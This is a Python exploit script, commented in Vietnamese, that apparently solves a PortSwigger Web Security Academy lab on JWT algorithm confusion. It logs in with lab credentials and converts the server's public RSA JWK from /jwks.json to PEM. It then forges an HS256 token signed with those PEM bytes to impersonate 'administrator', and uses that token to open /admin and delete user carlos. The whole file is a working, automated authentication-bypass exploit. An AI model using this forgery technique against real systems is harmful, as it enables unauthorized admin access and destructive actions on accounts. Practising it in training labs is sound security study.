# python jwt_attacks_solution_7.py -t https://0a7800ea0368b3d98124ed6e00ed001c.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import base64
import json
import hmac
import hashlib
import time


class JWTAttackExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    @staticmethod
    def b64url_decode(data: str) -> bytes:
        """Base64url decode có padding."""
        padding = '=' * (-len(data) % 4)
        return base64.urlsafe_b64decode(data + padding)

    @staticmethod
    def b64url_encode(data: bytes) -> str:
        """Base64url encode không padding (đúng chuẩn JWT)."""
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    # ------------------------------------------------------------------
    # DER encoding thủ công (không cần thư viện cryptography)
    # ------------------------------------------------------------------
    @staticmethod
    def _der_len(n: int) -> bytes:
        """Encode độ dài DER."""
        if n < 0x80:
            return bytes([n])
        b = n.to_bytes((n.bit_length() + 7) // 8, 'big')
        return bytes([0x80 | len(b)]) + b

    @staticmethod
    def _der_int(i: int) -> bytes:
        """Encode số nguyên DER (INTEGER)."""
        b = i.to_bytes((i.bit_length() + 7) // 8 or 1, 'big')
        if b[0] & 0x80:
            b = b'\x00' + b
        return b'\x02' + JWTAttackExploit._der_len(len(b)) + b

    @staticmethod
    def _der_seq(*parts: bytes) -> bytes:
        """Encode DER SEQUENCE."""
        body = b''.join(parts)
        return b'\x30' + JWTAttackExploit._der_len(len(body)) + body

    def jwk_to_pem(self, jwk: dict) -> str:
        """Chuyển JWK (RSA) sang PEM SubjectPublicKeyInfo."""
        n = int.from_bytes(self.b64url_decode(jwk["n"]), 'big')
        e = int.from_bytes(self.b64url_decode(jwk["e"]), 'big')

        # RSAPublicKey ::= SEQUENCE { modulus INTEGER, publicExponent INTEGER }
        rsa_pub = self._der_seq(self._der_int(n), self._der_int(e))

        # AlgorithmIdentifier ::= SEQUENCE { rsaEncryption OID, NULL }
        alg_id = self._der_seq(
            b'\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01',
            b'\x05\x00'
        )

        # SubjectPublicKeyInfo ::= SEQUENCE { algorithm, BIT STRING }
        spki = self._der_seq(
            alg_id,
            b'\x03' + self._der_len(len(rsa_pub) + 1) + b'\x00' + rsa_pub
        )

        # Base64 + wrap 64 ký tự/dòng
        b64 = base64.b64encode(spki).decode()
        lines = [b64[i:i + 64] for i in range(0, len(b64), 64)]
        return (
            "-----BEGIN PUBLIC KEY-----\n"
            + "\n".join(lines)
            + "\n-----END PUBLIC KEY-----\n"
        )

    def decode_jwt(self, token: str):
        """Tách JWT thành (header_dict, payload_dict, signature_str)."""
        header_b64, payload_b64, signature = token.split('.')
        header = json.loads(self.b64url_decode(header_b64))
        payload = json.loads(self.b64url_decode(payload_b64))
        return header, payload, signature

    def build_jwt_hs256(self, header: dict, payload: dict, secret: bytes) -> str:
        """Ghép JWT mới, ký lại bằng HMAC-SHA256 với secret cho trước."""
        header_b64 = self.b64url_encode(
            json.dumps(header, separators=(',', ':')).encode()
        )
        payload_b64 = self.b64url_encode(
            json.dumps(payload, separators=(',', ':')).encode()
        )
        signing_input = f"{header_b64}.{payload_b64}".encode()
        signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
        signature_b64 = self.b64url_encode(signature)
        return f"{header_b64}.{payload_b64}.{signature_b64}"

    # ------------------------------------------------------------------
    # Core actions
    # ------------------------------------------------------------------
    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_session_jwt(self) -> str:
        """Lấy JWT từ cookie session sau khi login."""
        token = self.session.cookies.get("session")
        if not token:
            raise RuntimeError("Không tìm thấy cookie 'session' sau khi login")
        return token

    def fetch_jwks(self) -> dict:
        """Lấy JWK Set từ /jwks.json."""
        res = self.session.get(f"{self.url}/jwks.json")
        print(f"[*] GET /jwks.json → {res.status_code}")
        if res.status_code != 200:
            raise RuntimeError(f"Không lấy được JWKS: {res.status_code}")
        return res.json()

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text

    def get_admin_panel(self, token: str):
        """Gửi request /admin với JWT tùy chỉnh."""
        res = self.session.get(
            f"{self.url}/admin",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res

    def delete_user(self, token: str, username: str):
        """Gọi endpoint xóa user."""
        res = self.session.get(
            f"{self.url}/admin/delete?username={username}",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: JWT authentication bypass via algorithm confusion")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = JWTAttackExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # STEP 1: Login
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Lấy & decode JWT
    print("\n[*] STEP 2: Decode JWT")
    original_token = exploit_bot.get_session_jwt()
    header, payload, signature = exploit_bot.decode_jwt(original_token)
    print(f"    Header : {header}")
    print(f"    Payload: {payload}")
    print(f"    Sig    : {signature[:40]}...")

    # STEP 3: Lấy JWK từ /jwks.json + convert JWK → PEM
    print("\n[*] STEP 3: Lấy JWK từ /jwks.json + convert sang PEM")
    jwks = exploit_bot.fetch_jwks()
    jwk = jwks["keys"][0]
    kid = jwk["kid"]
    pem = exploit_bot.jwk_to_pem(jwk)
    print(f"    kid: {kid}")
    print("    PEM:")
    for line in pem.splitlines():
        print(f"        {line}")

    # STEP 4: Dựng JWT giả - alg=HS256, giữ nguyên kid, secret = PEM bytes
    print("\n[*] STEP 4: Dựng JWT với alg='HS256' + secret=PEM bytes")
    forged_header = {
        "kid": kid,
        "alg": "HS256"
    }
    forged_payload = dict(payload)
    forged_payload["sub"] = "administrator"
    forged_payload["exp"] = int(time.time()) + 7200  # gia hạn 2 giờ

    forged_token = exploit_bot.build_jwt_hs256(
        forged_header, forged_payload, secret=pem.encode()
    )
    print(f"    alg    : {forged_header['alg']}")
    print(f"    kid    : {forged_header['kid']}")
    print(f"    sub    : {forged_payload['sub']}")
    print(f"    secret : PEM bytes ({len(pem)} ký tự)")
    print(f"    Token  : {forged_token[:100]}...")

    # STEP 5: Verify bypass admin panel
    print("\n[*] STEP 5: Verify bypass /admin")
    res = exploit_bot.get_admin_panel(forged_token)
    print(f"    GET /admin → {res.status_code}")
    if res.status_code != 200:
        print("[-] Bypass thất bại, dừng.")
        return
    print("    [+] Bypass thành công, có quyền admin panel.")

    # STEP 6: Xóa carlos
    print("\n[*] STEP 6: Xóa user 'carlos'")
    res = exploit_bot.delete_user(forged_token, "carlos")
    print(f"    GET /admin/delete?username=carlos → {res.status_code}")

    # STEP 7: Kiểm tra lab solved
    print("\n[*] STEP 7: Kiểm tra trạng thái lab")
    time.sleep(1)
    if exploit_bot.check_solved():
        print("[+] Solved lab!")
    else:
        print("[-] Chưa solved, kiểm tra lại.")


if __name__ == "__main__":
    main()